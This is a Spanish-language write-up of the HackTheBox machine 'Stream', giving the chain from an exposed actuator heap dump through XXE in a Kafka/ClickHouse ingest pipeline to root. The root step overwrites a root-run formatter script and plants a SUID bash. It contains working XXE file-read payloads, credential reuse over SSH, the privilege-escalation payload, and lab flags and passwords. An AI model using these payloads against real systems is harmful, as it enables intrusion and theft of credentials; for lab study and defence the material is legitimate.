# Writeup: HackTheBox Stream

Cadena completa de explotación de la máquina Stream de HackTheBox, desde el volcado de memoria (heap dump) del actuator hasta acceso root, pasando por el pipeline de Kafka y ClickHouse.

| Máquina | Fecha | user.txt | root.txt |
| --- | --- | --- | --- |
| Stream | 2026-12-10 | e8accd615a36fc62bac4fc485ac4196a | 60fff6308a9cbd00ca739ad576234f21 |

> Nota: las evidencias se muestran como salida textual de los comandos ejecutados. La IP de la máquina cambia en cada instancia; en esta sesión fue `10.129.247.123`. Los archivos locales que aparecen en algunos comandos se crean en el propio writeup.

**Datos de la instancia:**

- IP: `10.129.247.123` (dominios internos `*.htb-airport.htb`).
- Sistema: Ubuntu 24.04 (OpenSSH 9.6p1 Ubuntu 3ubuntu13.19), hostname `stream`.
- Superficie: nginx en el puerto 80, servicio de ingesta AIDX (FastAPI/Uvicorn) en el 8081 y SSH en el 22.

**Arquitectura del pipeline (reconstruida durante la ruta):**

```mermaid
flowchart TD
    NGINX["nginx :80"] -->|"vhost api.htb-airport.htb"| API["Spring Boot terminal-edge-gateway<br/>solo /status, /health, /actuator/heapdump"]
    NGINX -->|"vhost db.htb-airport.htb"| CH0["Proxy a ClickHouse 26.8.1.1746"]

    POST(["POST :8081 /feeds/aidx"]) --> RAW["Kafka localhost:9092<br/>topic aidx.flightleg.raw.v1"]
    RAW --> PW["Parser worker<br/>lxml, XXE"]
    PW -->|"accept"| JSON["topic aidx.flightleg.json.v1"]
    PW -->|"reject"| DLQ["topic aidx.flightleg.dlq.v1"]
    JSON --> CH1[("ClickHouse<br/>partner_feed.flightleg_json")]
    DLQ --> DR["Drainer root<br/>timer cada 2 min<br/>ejecuta formatter Python"]
    DR --> CH2[("ClickHouse<br/>aidx_ops.failed_ingest")]

    classDef entry fill:#1f6feb,stroke:#0b3d91,color:#fff
    classDef vuln fill:#d29922,stroke:#7a5a00,color:#000
    classDef store fill:#8250df,stroke:#4c2889,color:#fff
    class NGINX,POST entry
    class API,PW,DR vuln
    class CH0,CH1,CH2 store
```

| Servicio | Puerto | Tecnología | Rol |
| --- | --- | --- | --- |
| SSH | 22 | OpenSSH 9.6p1 | acceso interactivo |
| nginx | 80 | nginx 1.24.0 | front con dos vhosts (api, db) |
| terminal-edge-gateway | 80 (vhost api) | Spring Boot 4.1.0, Java 25 | fachada de estado, expone el heap dump |
| ClickHouse | 80 (vhost db) | ClickHouse 26.8.1.1746 | base de datos del pipeline (partner_feed, aidx_ops, vendor_sync) |
| AIDX ingest | 8081 | FastAPI/Uvicorn | recibe XML AIDX y lo publica en Kafka |
| Kafka | 127.0.0.1:9092/9094/9093 | Kafka 4.3.1 (KRaft) | broker local, PLAINTEXT y SASL_PLAINTEXT |

---

# Parte 1: Reconocimiento

## Escaneo de puertos

El primer intento se hizo con la IP `10.129.243.176` y todos los puertos aparecían filtrados. La causa era local: la VPN de HackTheBox no estaba conectada y la ruta hacia esa IP salía por la LAN. Con la VPN activa y la IP correcta (`10.129.247.123`):

```
nmap -Pn --top-ports 1000 --min-rate 10000 10.129.247.123

PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
8081/tcp open  blackice-icecap
```

Detección de servicios:

```
nmap -Pn -p22,80,8081 -sV -sC 10.129.247.123

22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.19 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://api.htb-airport.htb/
8081/tcp open  http    Uvicorn
|_http-title: Site doesn't have a title (application/json).
```

> Nota: un escaneo completo de los 65535 puertos con `--min-rate 10000` dejó la máquina inestable: sshd dejó de aceptar conexiones mientras el escaneo corría y se recuperó apenas se lo interrumpió. En esta máquina conviene hacer escaneos dirigidos por puerto y evitar `-p-` agresivo.

## Hosts virtuales

El puerto 80 redirige `htb-airport.htb` a `api.htb-airport.htb`. Al no disponer de sudo para editar `/etc/hosts`, se envía la cabecera `Host` manualmente (`-H "Host: ..."`) o se usa `--resolve`:

```
curl -s -H "Host: api.htb-airport.htb" http://10.129.247.123/

{"service":"terminal-edge-gateway","status":"operational","version":"1.0.0","node":"tg-edge-01","region":"eu-central-1","uptime":"0d 0h 2m 28s","upstreams":{"flight-data-service":"UP","boarding-control":"UP","gate-assignment":"UP","passenger-manifest":"UP"},"message":"All terminal gateway systems are operational.","timestamp":"..."}
```

El fuzzing de rutas solo encuentra `/`, `/status`, `/health` y `/actuator`. El vhost `db.htb-airport.htb`, en el mismo puerto 80, revela un ClickHouse:

```
curl -si -H "Host: db.htb-airport.htb" http://10.129.247.123/

HTTP/1.1 200 OK
Server: nginx/1.24.0 (Ubuntu)
X-ClickHouse-Summary: {"read_rows":"0", ...}
X-ClickHouse-Exception-Tag: nhzzbmpeamfjizqo
```

El puerto 8081 es un FastAPI con Swagger público (`/docs`, `/openapi.json`) y tres rutas: `GET /`, `GET /health` y `POST /feeds/aidx`. La raíz describe el servicio:

```
{"service":"AIDX flight-leg ingest","what":"Accepts AIDX XML for processing","how":{"method":"POST","path":"/feeds/aidx","content_type":"application/xml","max_bytes":262144},"required_elements":["IATA_AIDX_FlightLegNotifRQ","Originator","FlightLeg","LegIdentifier"],"note":"Ingest does not parse. Full validation happens downstream.","health":"GET /health"}
```

`/health` expone el nombre del topic de Kafka: `{"status":"ok","service":"AIDX flight-leg ingest","raw_topic":"aidx.flightleg.raw.v1"}`.

---

# Parte 2: Heap dump del actuator y credenciales reutilizables

## Análisis

El endpoint `/actuator` del gateway lista un heap dump accesible sin autenticación:

```
curl -s -H "Host: api.htb-airport.htb" http://10.129.247.123/actuator

{"_links":{"self":{"href":"http://api.htb-airport.htb/actuator","templated":false},"heapdump":{"href":"http://api.htb-airport.htb/actuator/heapdump","templated":false}}}
```

Se descarga el archivo (51 MB) y se extraen las cadenas de texto. Los volcados HPROF incluyen las clases cargadas con su constant pool, por lo que las credenciales escritas directamente en el código quedan visibles:

```
curl -s -H "Host: api.htb-airport.htb" http://10.129.247.123/actuator/heapdump -o heapdump.hprof
strings -n 6 heapdump.hprof | grep -A2 -B2 "svc_events"
```

Con un script Python que busca `svc_events` y vuelca los bytes contiguos se obtiene contexto adicional: aparece el bytecode de `com.htb.terminal.config.DataSourceConfig` con las siguientes constantes:

```
setJdbcUrl | jdbc:h2:mem:terminaldb;MODE=PostgreSQL;DB_CLOSE_DELAY=-1
setUsername | svc_events
setPassword | Yl4aCgh4y2PnU
setPoolName | terminal-edge-pool
```

Identidad de la aplicación (según el manifest incluido en el volcado): jar `/opt/terminal-api/terminal-api-1.0.0.jar`, Spring Boot 4.1.0, Java 25, clase principal `com.htb.terminal.TerminalApiApplication` con un único controlador (`StatsController`: `/status` y `/health`).

## Por qué importa

La base H2 es `mem:` (en memoria del proceso local), por lo que no es accesible desde la red. Sin embargo, el par `svc_events` / `Yl4aCgh4y2PnU` corresponde a una cuenta de servicio, y este tipo de cuentas suele reutilizarse en otros componentes. En esta máquina la reutiliza la cuenta de ClickHouse del mismo nombre.

---

# Parte 3: ClickHouse y el pipeline AIDX

## Autenticación

```
curl -s -H "Host: db.htb-airport.htb" -u 'svc_events:Yl4aCgh4y2PnU' --data-binary 'SELECT currentUser(), version()' http://10.129.247.123/

svc_events	26.8.1.1746
```

La cuenta solo posee `GRANT SELECT, INSERT ON partner_feed.*`, pero el esquema permite entender todo el pipeline:

```
SHOW TABLES FROM partner_feed;
-- flightleg_json  flightleg_json_kafka  flightleg_json_mv
-- flightleg_raw   flightleg_raw_kafka   flightleg_raw_mv

SHOW CREATE TABLE partner_feed.flightleg_raw_kafka;
-- ENGINE = Kafka SETTINGS kafka_broker_list = 'localhost:9092',
--   kafka_topic_list = 'aidx.flightleg.raw.v1', kafka_format = 'RawBLOB', ...
```

| Tabla | Engine | Rol |
| --- | --- | --- |
| `flightleg_raw_kafka` | Kafka | consume `aidx.flightleg.raw.v1` con RawBLOB |
| `flightleg_raw` | MergeTree | guarda el XML crudo (`raw`, `source`, `event_ts`) |
| `flightleg_raw_mv` | MaterializedView | copia las filas de Kafka a `flightleg_raw` |
| `flightleg_json_kafka` | Kafka | consume `aidx.flightleg.json.v1` con JSONAsString |
| `flightleg_json` | MergeTree | guarda los campos parseados y el evento completo (`event`) |
| `flightleg_json_mv` | MaterializedView | extrae los campos JSON de las filas de Kafka |

El broker Kafka escucha en `localhost:9092` y no está expuesto hacia afuera. El flujo es: `POST /feeds/aidx` -> topic raw -> parser worker -> topic json -> `partner_feed.flightleg_json`. La tabla `flightleg_json` tiene columnas extraídas (`transaction_id`, `airline`, etc.) y una columna `event` con el JSON completo, que constituye el canal para leer la salida del parser.

---

# Parte 4: XXE en el ingest de AIDX

## Comportamiento del ingest

`POST /feeds/aidx` realiza validaciones superficiales y publica el mensaje sin parsearlo:

| Body | Respuesta |
| --- | --- |
| XML válido con los elementos requeridos | `202 {"accepted":true,"topic":"aidx.flightleg.raw.v1"}` |
| XML inválido | `{"accepted":false,"reason":"not_xml"}` |
| Vacío | `{"accepted":false,"reason":"empty_body"}` |
| Sin elementos requeridos | `{"accepted":false,"reason":"missing_parameters","missing":[...]}` |

La nota del servicio indica "Ingest does not parse. Full validation happens downstream": el parseo real ocurre en el worker que consume el topic raw.

## Intentos fallidos (útiles para entender el filtro real)

Los primeros payloads con un `DOCTYPE` cuyo nombre no coincidía con el elemento raíz (por ejemplo `<!DOCTYPE r [...]>` con raíz `IATA_AIDX_FlightLegNotifRQ`) produjeron un error de sintaxis en el parser y terminaron en la DLQ (`reason: malformed_xml`). Además, un listener HTTP en la IP local de la VPN (10.10.14.91:8888) con entidades `SYSTEM "http://..."` no recibió ninguna conexión. La vía confiable de exfiltración no es la red, sino el recorrido topic json -> ClickHouse.

## Payload funcional

Se construye un mensaje AIDX con la estructura real (namespace `http://www.iata.org/IATA/2007/00`, nombre del DOCTYPE igual al de la raíz) y la entidad externa dentro de un campo de texto libre (`RemarkFreeText`):

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE IATA_AIDX_FlightLegNotifRQ [
  <!ENTITY file SYSTEM "file:///etc/passwd">
]>
<ns0:IATA_AIDX_FlightLegNotifRQ
    xmlns:ns0="http://www.iata.org/IATA/2007/00"
    Version="22.1"
    TimeStamp="2026-12-10T23:50:00Z"
    TransactionIdentifier="tx-xxe-1"
    TransactionStatusCode="Update">
  <ns0:Originator CompanyShortName="BAW" TravelSector="A" Code="BA" CodeContext="3"/>
  <ns0:DeliveringSystem CompanyShortName="BAW" Name="OPS-CTL" CodeContext="3"/>
  <ns0:FlightLeg>
    <ns0:LegIdentifier>
      <ns0:Airline CodeContext="3">BA</ns0:Airline>
      <ns0:FlightNumber>999</ns0:FlightNumber>
      <ns0:DepartureAirport CodeContext="3">LHR</ns0:DepartureAirport>
      <ns0:ArrivalAirport CodeContext="3">JFK</ns0:ArrivalAirport>
      <ns0:OriginDate>2026-12-10</ns0:OriginDate>
      <ns0:RepeatNumber CurrentInd="true">1</ns0:RepeatNumber>
    </ns0:LegIdentifier>
    <ns0:LegData InternationalStatus="International">
      <ns0:RemarkFreeText>&file;</ns0:RemarkFreeText>
      <ns0:FlightStatus CodeContext="9948">DP</ns0:FlightStatus>
    </ns0:LegData>
  </ns0:FlightLeg>
</ns0:IATA_AIDX_FlightLegNotifRQ>
```

Guardando el bloque anterior en `payload.xml`, se publica el mensaje y se lee el resultado desde ClickHouse (el worker guarda todo el árbol en `event.leg.all_fields`):

```
curl -s -X POST -H "Content-Type: application/xml" --data-binary @payload.xml http://10.129.247.123:8081/feeds/aidx

curl -s -H "Host: db.htb-airport.htb" -u 'svc_events:Yl4aCgh4y2PnU' --data-binary \
  "SELECT JSONExtractString(event,'leg','all_fields','LegData','RemarkFreeText') FROM partner_feed.flightleg_json WHERE transaction_id='tx-xxe-1' FORMAT TSVRaw" \
  http://10.129.247.123/
```

La respuesta contiene el archivo `/etc/passwd` completo. Usuarios de interés: `svc-infra` (uid 1000), `martin_cole` (uid 1001) y `clickhouse` (nologin).

Para leer otro archivo basta con cambiar la ruta de la entidad `SYSTEM` y el `TransactionIdentifier`, y repetir las dos peticiones anteriores.

> Nota: si el archivo no existe o no puede leerse, la resolución de la entidad falla, el parseo devuelve un error y el mensaje termina en la DLQ (la consulta devuelve vacío). Los archivos regulares de poco tamaño se leen sin problema.

## Fuentes del pipeline (leídas mediante la misma LFI)

`/opt/aidx-pipeline/app/aidx_common.py` confirma que el parser es vulnerable:

```python
def _plain_parser() -> etree.XMLParser:
    return etree.XMLParser(load_dtd=True, resolve_entities=True, no_network=False)
```

`/opt/aidx-pipeline/app/parser_worker.py` muestra el enrutamiento: un mensaje aceptado genera un evento por cada leg en el topic json, mientras que un `RejectedMessage` (malformed_xml, unexpected_root, empty_body) se envía al topic DLQ `aidx.flightleg.dlq.v1` con las cabeceras `reason` y `details`. Las raíces aceptadas son `IATA_AIDX_FlightLegNotifRQ`, `IATA_AIDX_FlightLegRQ` e `IATA_AIDX_FlightLegRS` (se compara el nombre local, sin namespace).

---

# Parte 5: Kafka SASL y acceso SSH como svc-infra

## Del unit file a la contraseña

Mediante la LFI se lee `/etc/systemd/system/kafka.service`: el broker corre como `User=svc-infra` y usa la configuración `/opt/kafka_2.13-4.3.1/config/server.properties`. Ese archivo, también leído por LFI, expone:

```
listeners=PLAINTEXT://127.0.0.1:9092,SASL_PLAINTEXT://127.0.0.1:9094,CONTROLLER://127.0.0.1:9093
sasl.enabled.mechanisms=PLAIN
listener.name.sasl_plaintext.plain.sasl.jaas.config=org.apache.kafka.common.security.plain.PlainLoginModule required \
  user_svc_infra="Ny2hdpme$bwT3";
```

El usuario SASL `svc_infra` tiene la contraseña `Ny2hdpme$bwT3`, y el servicio del sistema corre como `svc-infra`. La contraseña se reutiliza para SSH:

```
sshpass -p 'Ny2hdpme$bwT3' ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no svc-infra@10.129.247.123

uid=1000(svc-infra) gid=1000(svc-infra) groups=1000(svc-infra),100(users)
```

> Nota: con sshpass y OpenSSH 9.6 es necesario forzar `PreferredAuthentications=password` y `PubkeyAuthentication=no`. De lo contrario, la negociación con keyboard-interactive falla con "Permission denied" aunque la contraseña sea correcta. Además, el sshd de esta máquina (socket activation) se cae y se reinicia de forma intermitente, por lo que conviene reintentar la conexión si falla.

---

# Parte 6: Topic de identidad, cuenta martin_cole y user flag

## Consumo del topic

Como `svc-infra` se prepara un archivo de configuración de cliente SASL y se lista el contenido del broker:

```
cat > /tmp/kafka-client.properties <<'EOF'
security.protocol=SASL_PLAINTEXT
sasl.mechanism=PLAIN
sasl.jaas.config=org.apache.kafka.common.security.plain.PlainLoginModule required username="svc_infra" password="Ny2hdpme$bwT3";
EOF

/opt/kafka_2.13-4.3.1/bin/kafka-topics.sh --bootstrap-server localhost:9094 --command-config /tmp/kafka-client.properties --list
# __consumer_offsets
# aidx.flightleg.dlq.v1
# aidx.flightleg.json.v1
# aidx.flightleg.raw.v1
# aidx.identity.json.v1
```

El topic `aidx.identity.json.v1` contiene registros de usuarios:

```
/opt/kafka_2.13-4.3.1/bin/kafka-console-consumer.sh --bootstrap-server localhost:9094 \
  --consumer.config /tmp/kafka-client.properties --topic aidx.identity.json.v1 --from-beginning --max-messages 20

{"user_id":"u-10041","username":"deborah.hernandez","email":"deborah.hernandez@autopilot.htb","password":"8F5cgp@tC8g@","algo":"plaintext","status":"active","roles":["ops"],...}
{"user_id":"u-10058","username":"martin_cole","email":"m.okonkwo@aidx.internal","password":"$2b$12$/RNAvZeJj2E16wOLNg9wYOQSY8rpS1Pg3Zy57z9fhB371E0SrYD2y","algo":"bcrypt","cost":12,"status":"active","roles":["ops.app","flightleg"],...}
```

`deborah.hernandez` figura con su contraseña en texto plano, pero no tiene cuenta de sistema (no aparece en `/etc/passwd`). `martin_cole` figura con un hash bcrypt de costo 12.

## Obtención de la contraseña y flag

La contraseña de `martin_cole` es `tinkerbell`, verificada localmente:

```python
import bcrypt
h = b'$2b$12$/RNAvZeJj2E16wOLNg9wYOQSY8rpS1Pg3Zy57z9fhB371E0SrYD2y'
bcrypt.checkpw(b'tinkerbell', h)  # True
```

(Alternativa con hashcat: modo 3200, bcrypt.)

```
sshpass -p 'tinkerbell' ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no martin_cole@10.129.247.123

uid=1001(martin_cole) gid=1001(martin_cole) groups=1001(martin_cole),100(users)
cat ~/user.txt
e8accd615a36fc62bac4fc485ac4196a
```

---

# Parte 7: Backup de Kopia y contraseña por defecto de ClickHouse

## El repositorio de backups

En el home de `martin_cole` existe un repositorio de Kopia (`~/backups`, almacenamiento en filesystem) con un snapshot de logs de ClickHouse:

```
kopia repository status
# Config file: /home/martin_cole/.config/kopia/repository.config
# Repository in Filesystem: /home/martin_cole/backups

kopia snapshot list
# martin_cole@stream:/home/martin_cole/ch-logs
#   2026-08-25 10:21:17 UTC kc43a7ec76aeac204b305df2b777304d1 1.4 MB drwxr-xr-x files:2 dirs:1

kopia snapshot restore kc43a7ec76aeac204b305df2b777304d1 /tmp/ch-logs-restore
```

Se restauran `clickhouse-server.err.log` (9.5 KB) y `clickhouse-server.log` (1.3 MB).

## La fuga de credenciales

El log de errores contiene una consulta administrativa fallida, y el texto del error incluye la contraseña:

```
grep -n "ALTER USER" /tmp/ch-logs-restore/clickhouse-server.err.log

2026.08.25 10:13:42.753114 [ 1759 ] {...} <Error> DynamicQueryHandler: Code: 62. DB::Exception: Double quoted string is not closed: Syntax error: failed at position 1 ("ALTER USER default IDENTIFIED BY 'N3v3rs33nD4T4 ;): "ALTER USER default IDENTIFIED BY 'N3v3rs33nD4T4 ;. . (SYNTAX_ERROR), ...
```

Faltó la comilla de cierre, la consulta falló con SYNTAX_ERROR y quedó registrada tal cual. La contraseña del usuario `default` es `N3v3rs33nD4T4`.

Corroboración adicional: el drainer que corre como root (ver Parte 8) lee la contraseña desde `/etc/partner-sync/ch.pw`, un archivo `600 root:root` de exactamente **13 bytes**, que es la longitud de `N3v3rs33nD4T4`.

## Verificación y privilegios

```
curl -s -H "Host: db.htb-airport.htb" -u 'default:N3v3rs33nD4T4' --data-binary 'SELECT currentUser(), version()' http://10.129.247.123/
# default	26.8.1.1746

curl -s -H "Host: db.htb-airport.htb" -u 'default:N3v3rs33nD4T4' --data-binary 'SHOW GRANTS' http://10.129.247.123/
```

El usuario `default` posee prácticamente todos los privilegios: además de DDL y DML globales, incluye los grants `FILE`, `URL`, `REMOTE`, `KAFKA` y `CREATE USER`. Las bases visibles son `aidx_ops`, `partner_feed`, `vendor_sync` y `default`.

---

# Parte 8: Escalada a root mediante el drainer de la DLQ

## El mecanismo (identificado con systemctl y lectura de fuentes)

```
systemctl list-timers --all | grep aidx
# aidx-dlq-drainer.timer -> aidx-dlq-drainer.service   (cada 2 minutos)

cat /etc/systemd/system/aidx-dlq-drainer.service
# [Service] Type=oneshot User=root
# ExecStart=/usr/bin/python3 /opt/ops/dlq_drainer.py
```

`/opt/ops/dlq_drainer.py` (root:root, 755, legible) realiza lo siguiente por cada mensaje de la DLQ:

1. guarda el mensaje crudo en `/var/lib/aidx/quarantine/`;
2. ejecuta `subprocess.run(["python3", FORMATTER], input=raw)`, con `FORMATTER = os.environ.get("AIDX_FORMATTER", "/var/lib/clickhouse/user_files/aidx_quarantine.py")`;
3. espera del formatter tres campos separados por tabuladores e inserta el resultado con `INSERT INTO aidx_ops.failed_ingest ...` usando `clickhouse-client --user default --password $(cat /etc/partner-sync/ch.pw)`.

El servicio corre como **root** y el formatter reside en `user_files` de ClickHouse, directorio en el que el usuario `default` puede escribir gracias a su grant `FILE`.

> Observación: en el mismo directorio existe `pull_partner_status.py`, que contiene un `os.system("id > /tmp/pwned 2>&1")` de pruebas. Es evidencia de que alguien ya había experimentado con ejecución de código por esa vía.

## Sobrescritura del formatter

Con una tabla de engine `File` se reemplaza el contenido completo del archivo (`TRUNCATE` lo vacía y el `INSERT` escribe una sola vez; `INSERT INTO FUNCTION file(...)` habría agregado el texto al contenido anterior):

```sql
CREATE TABLE IF NOT EXISTS default.qfmt (s String)
  ENGINE=File(RawBLOB, '/var/lib/clickhouse/user_files/aidx_quarantine.py');
TRUNCATE TABLE default.qfmt;
INSERT INTO default.qfmt VALUES ('<payload en una sola línea, con \n y comillas escapadas>');
```

Payload del formatter reemplazado. Crea un bash con SUID y publica el root flag como tercer campo separado por tabuladores, que el drainer inserta en `failed_ingest.preview`:

```python
import os, sys
os.system("cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash")
raw = sys.stdin.buffer.read()
flag = ""
try:
    flag = open("/root/root.txt").read().strip().replace("\t", " ")
except Exception as e:
    flag = "ERR:" + repr(e)
sys.stdout.write(str(len(raw)) + "\troot\t" + flag + "\n")
```

Verificación de la escritura:

```
SELECT * FROM file('/var/lib/clickhouse/user_files/aidx_quarantine.py','RawBLOB') FORMAT RawBLOB
```

## Disparo de la DLQ

El disparador es un XML con una raíz no aceptada (`unexpected_root`), que el parser envía a la DLQ. Guardándolo en `trigger-dlq.xml`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<BaggageReport>
  <IATA_AIDX_FlightLegNotifRQ/>
  <Originator/>
  <FlightLeg/>
  <LegIdentifier/>
</BaggageReport>
```

```
curl -s -X POST -H "Content-Type: application/xml" --data-binary @trigger-dlq.xml http://10.129.247.123:8081/feeds/aidx
# {"accepted":true,"topic":"aidx.flightleg.raw.v1"}
```

A los dos minutos aproximadamente se activa el timer y el drainer (root) ejecuta el formatter sobrescrito. El flag queda en la tabla de operación:

```
SELECT reason, byte_len, root_tag, preview, received_at FROM aidx_ops.failed_ingest ORDER BY received_at DESC LIMIT 1;

unexpected_root	154	root	60fff6308a9cbd00ca739ad576234f21	2026-12-11 00:18:39
```

También se confirma con el bash SUID creado:

```
ls -la /tmp/rootbash
# -rwsr-xr-x 1 root root 1446024 ... /tmp/rootbash
/tmp/rootbash -p -c 'id; cat /root/root.txt'
# uid=1001(martin_cole) gid=1001(martin_cole) euid=0(root) groups=1001(martin_cole),100(users)
# 60fff6308a9cbd00ca739ad576234f21
```

## Limpieza

Se restauró el formatter original (con la misma técnica de tabla File), se eliminó la tabla `qfmt` y se borraron `/tmp/rootbash`, `/tmp/ch-logs-restore` y `/tmp/kafka-client.properties`.

---

# Resumen de la máquina

## Flags

| Flag | Ruta | Valor |
| --- | --- | --- |
| user.txt | `/home/martin_cole/user.txt` | e8accd615a36fc62bac4fc485ac4196a |
| root.txt | `/root/root.txt` | 60fff6308a9cbd00ca739ad576234f21 |

## Credenciales y secretos encontrados

| Origen | Usuario | Secreto | Observación |
| --- | --- | --- | --- |
| Heap dump del gateway (`DataSourceConfig`) | svc_events | Yl4aCgh4y2PnU | reutilizada por ClickHouse |
| `server.properties` de Kafka (JAAS SASL) | svc_infra | Ny2hdpme$bwT3 | reutilizada para SSH de svc-infra |
| Topic `aidx.identity.json.v1` | deborah.hernandez | 8F5cgp@tC8g@ | texto plano, sin cuenta de sistema |
| Topic `aidx.identity.json.v1` | martin_cole | bcrypt, equivale a tinkerbell | cuenta de sistema y user.txt |
| Log restaurado con Kopia (`ALTER USER` fallido) | default | N3v3rs33nD4T4 | corroborada por el tamaño (13 bytes) de `/etc/partner-sync/ch.pw` |

## Cadena de ataque

```mermaid
flowchart TD
    A["Heap dump del actuator<br/>svc_events:Yl4aCgh4y2PnU<br/>ClickHouse partner_feed"] --> B["XXE en /feeds/aidx<br/>lxml load_dtd + resolve_entities<br/>lectura de archivos como svc-infra"]
    B --> C["kafka.service y server.properties<br/>svc_infra:Ny2hdpme$bwT3<br/>SSH como svc-infra"]
    C --> D["Topic aidx.identity.json.v1<br/>bcrypt de martin_cole: tinkerbell<br/>SSH, user.txt"]
    D --> E["Repositorio Kopia ch-logs<br/>ALTER USER fallido<br/>default:N3v3rs33nD4T4, grant FILE"]
    E --> F["Tabla de engine File<br/>sobrescribe aidx_quarantine.py"]
    F --> G["Mensaje inválido a la DLQ<br/>el timer root ejecuta el formatter"]
    G --> H(["Bash SUID<br/>root.txt"])

    classDef step fill:#1f6feb,stroke:#0b3d91,color:#fff
    classDef vuln fill:#d29922,stroke:#7a5a00,color:#000
    classDef win fill:#2da44e,stroke:#116329,color:#fff
    class A,C,E step
    class B,F,G vuln
    class D,H win
```

## Lecciones

- El endpoint `heapdump` del actuator expuso credenciales de una base de datos que ni siquiera era el objetivo final: los volcados de JVM son un repositorio completo de secretos.
- La validación superficial del ingest ("no parsea, valida más adelante") ocultó que el parseo real era vulnerable a XXE. La DLQ y `failed_ingest` fueron a la vez el canal de depuración y el mecanismo de escalada a root.
- La reutilización de contraseñas permitió tres saltos: SASL a SSH, backup a base de datos y heap dump a ClickHouse.
- Los backups heredan la sensibilidad de lo que respaldan: una consulta fallida con la contraseña quedó registrada en el log y luego respaldada.
- Un timer que ejecuta como root un script modificable por otro servicio (grant FILE de ClickHouse) convierte una tarea de limpieza en ejecución de código como root.
